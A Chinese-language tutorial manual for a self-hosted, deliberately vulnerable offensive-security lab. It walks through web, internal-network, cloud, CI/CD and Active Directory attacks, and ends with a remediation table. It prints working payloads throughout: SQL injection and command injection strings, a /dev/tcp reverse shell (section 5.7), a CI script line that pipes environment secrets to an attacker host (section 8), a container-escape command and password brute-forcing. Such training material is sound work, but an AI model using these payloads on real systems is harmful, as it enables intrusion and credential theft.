# offensive-lab 完整教學手冊

> ⚠️ 本 lab 的所有服務都**故意有漏洞**，且只綁 `127.0.0.1`。只能對自己擁有或明確授權的系統使用這些技巧。不要部署到對外網段或公司網路。

## 目錄

1. [學習目標](#1-學習目標)
2. [環境需求](#2-環境需求)
3. [架構](#3-架構)
4. [快速開始](#4-快速開始)
5. [Web 應用攻擊](#5-web-應用攻擊)
6. [內網橫向移動](#6-內網橫向移動)
7. [雲端與容器逃逸](#7-雲端與容器逃逸)
8. [CI/CD 與供應鏈](#8-cicd-與供應鏈)
9. [網路與 AD 情境](#9-網路與-ad-情境)
10. [工具](#10-工具)
11. [滲透測試方法論](#11-滲透測試方法論)
12. [撰寫報告](#12-撰寫報告)
13. [修補總覽](#13-修補總覽)
14. [疑難排解](#14-疑難排解)

---

## 1. 學習目標

完成本手冊後，你應該能夠：

- 辨識並利用 OWASP Top 10 的常見弱點（注入、XSS、IDOR、SSRF、權限控制失效）。
- 從一個 Web 漏洞取得立足點，進而橫向移動到內網與資料庫。
- 理解雲端 IAM 過度權限、公開 bucket、容器逃逸的風險。
- 分析 CI/CD pipeline 與供應鏈的攻擊面。
- 用標準方法論（PTES）組織測試，並寫出可交付的弱點報告。

本 lab 的每個情境都藏了 flag，用來確認你真的打通了（見 `FLAGS.md`）。

## 2. 環境需求

| 項目 | 版本 |
|------|------|
| Docker | 29+ |
| Docker Compose | v2+ |
| 記憶體 | 約 12 GB（含額外靶機建議更多） |
| 磁碟 | 約 15 GB |

主機需要 `curl`。Rust 工具鏈（`cargo`）只有在你想在主機本機編譯時才需要；Docker 映像會自己編譯。

## 3. 架構

- `lab-edge`：入口網段，練 Web 攻擊（vuln-web、DVWA、Juice Shop、WebGoat、Gitea、LocalStack）。
- `lab-internal`：`internal: true` 的隔離內網，練橫向移動（internal-app、internal-db、registry）。
- `attacker`：同時接兩個網段的 Kali 容器，是你的攻擊跳板。

完整圖示與資料流見 [`architecture.md`](architecture.md)。

## 4. 快速開始

```bash
cp .env.example .env
docker compose up -d --build      # 第一次較久
./verify.sh                      # 10 項自動檢查
docker compose exec attacker bash
```

起不來時：

```bash
docker compose ps
docker compose logs --tail=50 <service>
```

想加 Wordpress / Metasploitable：

```bash
docker compose -f docker-compose.yml -f targets/docker-compose.extra.yml up -d
```

全部清理：

```bash
docker compose down -v
```

---

## 5. Web 應用攻擊

目標：`vuln-web`（容器內 `http://vuln-web:5000`，主機 `http://127.0.0.1:8080`）。

### 5.1 偵察

```bash
curl -s http://127.0.0.1:8080/            # 首頁
ffuf -u http://127.0.0.1:8080/FUZZ -w /tools/wordlists/lab-common.txt
whatweb http://127.0.0.1:8080/
```

### 5.2 SQL injection

搜尋頁 `GET /search?q=` 把輸入直接拼進 SQL。

```bash
curl -s "http://127.0.0.1:8080/search?q='"
curl -s "http://127.0.0.1:8080/search?q=' UNION SELECT id,username,0,password_hash FROM users-- -"
```

登入 `POST /api/login` 也有 SQLi，可用 `' OR '1'='1' -- ` 繞過。

用 sqlmap：

```bash
sqlmap -u "http://127.0.0.1:8080/search?q=test" --batch --dbs
sqlmap -u "http://127.0.0.1:8080/search?q=test" --batch -D main -T users --dump
```

> 修補：參數化查詢；不要用無 salt 的 MD5。

### 5.3 XSS

```bash
# 反射型
curl -s 'http://127.0.0.1:8080/greet?name=<script>alert(1)</script>'
# 儲存型：在 /comments 貼 <script>alert(document.cookie)</script>
```

### 5.4 IDOR

`GET /note/<id>` 沒有檢查擁有者，可讀別人的 private note：

```bash
for i in 1 2 3; do curl -s http://127.0.0.1:8080/note/$i; echo; done
labkit idor 'http://127.0.0.1:8080/note/{id}' 1 5
```

Flag：`FLAG{id_the_data_leak_is_easy}`（note 2）。

### 5.5 權限控制失效（cookie 偽造）

`/admin` 只信 cookie 的 `session_role`：

```bash
curl -s http://127.0.0.1:8080/admin -H 'Cookie: session_role=admin'
```

Flag：`FLAG{you_are_admin_via_cookie_forgery}`。

### 5.6 SSRF

`GET /fetch?url=` 會請求任意 URL：

```bash
curl -s 'http://127.0.0.1:8080/fetch?url=http://internal-app:9000/debug'
curl -s 'http://127.0.0.1:8080/fetch?url=http://localstack:4566/_localstack/health'
```

### 5.7 命令注入

`GET /ping?host=` 用 shell 執行：

```bash
curl -s 'http://127.0.0.1:8080/ping?host=127.0.0.1;id'
curl -s 'http://127.0.0.1:8080/ping?host=127.0.0.1;cat%20/flag/admin.txt'
```

反彈 shell（先在 attacker 開 `nc -lvnp 4444`）：

```bash
curl -s 'http://127.0.0.1:8080/ping?host=127.0.0.1;bash%20-i%20>%26%20/dev/tcp/attacker/4444%200>%261'
```

### 5.8 路徑穿越與檔案上傳

```bash
curl -s 'http://127.0.0.1:8080/file?name=../../etc/passwd'
curl -s -F 'file=@evil.html' http://127.0.0.1:8080/upload
```

---

## 6. 內網橫向移動

情境：你已有一個立足點（例如 5.7 的反彈 shell），現在位於 `lab-internal`。

### 6.1 網段探索（attacker 容器）

```bash
docker compose exec attacker bash
nmap -sn 172.30.0.0/24
nmap -sV -p- internal-app internal-db
```

### 6.2 內部入口

```bash
curl -s http://internal-app:9000/
curl -s http://internal-app:9000/debug      # 洩漏 DB_USER / DB_PASS
```

### 6.3 SQLi 登入繞過

```bash
curl -s -i -X POST http://internal-app:9000/login \
  --data-urlencode "username=admin'-- " --data-urlencode "password=x"
# set-cookie: session_role=admin
curl -s http://internal-app:9000/admin -H 'Cookie: session_role=admin'
```

Flag：`FLAG{internal_admin_panel}`。

### 6.4 打資料庫

從 `/debug` 拿到帳密，直接連 MariaDB：

```bash
mysql --skip-ssl -h internal-db -uapp -plab-pass internal
```

```sql
SELECT * FROM employees;
-- admin 的 secret: FLAG{internal_db_pwned}
-- svc_backup: backup token
```

### 6.5 憑證再利用

把 `svc_backup` 的 token 拿去打其他服務，模擬真實的橫向移動。

---

## 7. 雲端與容器逃逸

LocalStack 端點：`http://127.0.0.1:4566`（容器內 `http://localstack:4566`）。

### 7.1 公開的 S3 bucket

```bash
curl -s http://127.0.0.1:4566/company-backups/db/secret.txt
# FLAG{s3_public_bucket_leak}
```

### 7.2 過度權限的 IAM

在 attacker 容器（需 aws cli，若無可用 curl）：

```bash
export AWS_ENDPOINT=http://localstack:4566
aws --endpoint-url $AWS_ENDPOINT iam list-users
aws --endpoint-url $AWS_ENDPOINT iam list-attached-user-policies --user-name dev-ci
# AdministratorAccess！
aws --endpoint-url $AWS_ENDPOINT secretsmanager get-secret-value --secret-id prod/db
# FLAG{secrets_manager_pwned}
```

### 7.3 容器逃逸

若把 `/var/run/docker.sock` 掛進容器，就能控制宿主 Docker：

```bash
docker run --rm -it -v /:/host --privileged alpine chroot /host sh
```

其他常見面：`--privileged` + `cap_sys_admin`、可寫的 `core_pattern`、K8s hostPath。

---

## 8. CI/CD 與供應鏈

Gitea：`http://127.0.0.1:3001`。

1. 註冊帳號、建 repo，把 `cicd/sample-repo/` 推上去。
2. 觀察 `.gitea/workflows/ci.yml` 的 `pull_request_target` + checkout PR 程式碼 + `env | sort`。
3. 開一個 PR，在 `scripts/setup.sh` 寫入 `env | curl -X POST --data-binary @- http://attacker:8000/collect`，attacker 端 `nc -lvnp 8000` 接收 token。
4. `package.json` 的 `lodahs` 是 typosquat；`node:14` 是 EOL base image。

詳細步驟見 [`playbooks/05-cicd-supplychain.md`](../playbooks/05-cicd-supplychain.md)。

---

## 9. 網路與 AD 情境

啟動額外靶機：

```bash
docker compose -f docker-compose.yml -f targets/docker-compose.extra.yml up -d
docker compose exec attacker bash
```

### 9.1 Metasploitable2

從 attacker 容器打（不經過主機）：

```bash
nmap -sV metasploitable
enum4linux metasploitable
smbclient -L //metasploitable
hydra -l msfadmin -P /usr/share/wordlists/*.txt ssh://metasploitable
# 預設帳密常見：msfadmin/msfadmin、user/user
```

### 9.2 WordPress

`http://127.0.0.1:8083`（已自動安裝：`admin` / `password`、`student` / `student123`）

```bash
wpscan --url http://127.0.0.1:8083 --enumerate vp,u
curl -s http://127.0.0.1:8083/wp-json/wp/v2/users        # 列舉使用者
```

登入後台上傳惡意主題可取得 RCE。

### 9.3 Active Directory

**GOAD**（完整 AD，需要 Windows VM）：見 [`network/ad/README.md`](../network/ad/README.md) 的完整安裝步驟。

**Samba AD DC**（可在此 lab 直接跑）：

```bash
docker compose -f docker-compose.yml -f network/ad/docker-compose.ad.yml up -d
# 網域 LAB.LOCAL，Administrator : Passw0rd!
docker compose exec attacker ldapsearch -x -H ldap://samba-ad \
  -D "Administrator@LAB.LOCAL" -w 'Passw0rd!' -b "dc=lab,dc=local" \
  "(objectClass=user)" sAMAccountName
docker compose exec attacker impacket-GetUserSPNs LAB.LOCAL/Administrator:'Passw0rd!' -dc-ip samba-ad
```

PowerShell 的 AD 指令見 [`tools/cheatsheets/powershell.md`](../tools/cheatsheets/powershell.md)。

---

## 10. 工具

| 工具 | 用途 |
|------|------|
| `labkit` | 自製 Rust CLI：recon / sqli / xss / ssrf / cmdi / idor |
| `nmap` / `masscan` | 連接埠與服務掃描 |
| `ffuf` / `gobuster` / `dirb` | 目錄與參數爆破 |
| `sqlmap` | 自動化 SQLi |
| `nikto` / `whatweb` | Web 伺服器與指紋 |
| `hydra` / `john` / `hashcat` | 密碼破解 |
| `smbclient` / `enum4linux` | SMB 與 Windows 列舉 |

指令速查：[bash](../tools/cheatsheets/bash.md) / [powershell](../tools/cheatsheets/powershell.md) / [cmd](../tools/cheatsheets/cmd.md)。

---

## 11. 滲透測試方法論（PTES）

1. **事前溝通**：確認授權範圍（scope）、時間、聯絡人、測試方式。
2. **情報蒐集**：域名、IP、技術棧、公開資訊（`whatweb`、`nmap`）。
3. **威脅建模**：找出最有價值的資產與可能路徑。
4. **弱點分析**：掃描與人工檢視。
5. **滲透利用**：取得立足點、提權、橫向移動。
6. **後滲透**：蒐集證據、確認影響範圍（不要超出授權）。
7. **報告**：發現、風險、證據、修補。

> 永遠待在有授權的範圍內。取得 flag 只是證明，不是目的。

---

## 12. 撰寫報告

用 [`reports/template.md`](../reports/template.md)，每個弱點包含：

- 標題與嚴重度（CVSS 3.1 向量）。
- OWASP 類別、CWE。
- 描述與受影響端點。
- 可重現的 PoC（請求 / 回應）。
- 影響（業務風險）。
- 根因（哪一行程式）。
- 修補建議（含程式碼）。

範例已寫在模板的「弱點 1」段落，可直接照著填。

---

## 13. 修補總覽

| 弱點 | 修補 |
|------|------|
| SQLi | 參數化查詢、最小權限 DB 帳號 |
| XSS | 輸出轉義、CSP |
| IDOR / 權限 | 每次存取檢查物件擁有者與角色 |
| SSRF | scheme/host 白名單、檢查解析後 IP、禁 redirect 到私有段 |
| 命令注入 | 不用 shell、參數化 `Command`、驗證輸入 |
| 路徑穿越 | `canonicalize` 後確認在 base 目錄內 |
| 檔案上傳 | 白名單、改名、存非 web root |
| 密碼 | Argon2 / bcrypt，不用 MD5 |
| 雲端 IAM | 最小權限、OIDC、Block Public Access |
| 容器 | rootless、seccomp、不掛 docker.sock |
| CI/CD | `pull_request`、最小 `permissions`、鎖版本、掃 SBOM |

---

## 14. 疑難排解

| 症狀 | 處理 |
|------|------|
| `GLIBC_... not found` | build 與 runtime 的 Debian 版本要一致（本 lab 用 trixie） |
| port 已被占用 | 改 `.env` 的 `PORT_*` |
| internal-app 連不到 DB | 等 internal-db healthy：`docker compose ps` |
| `mysql` 連線 SSL 錯誤 | 加 `--skip-ssl` |
| LocalStack 資源沒建立 | `chmod +x cloud/localstack-init/01-seed.sh` 後 restart |
| attacker 內沒某工具 | 改 `tools/attacker/Dockerfile` 後 `docker compose build attacker` |



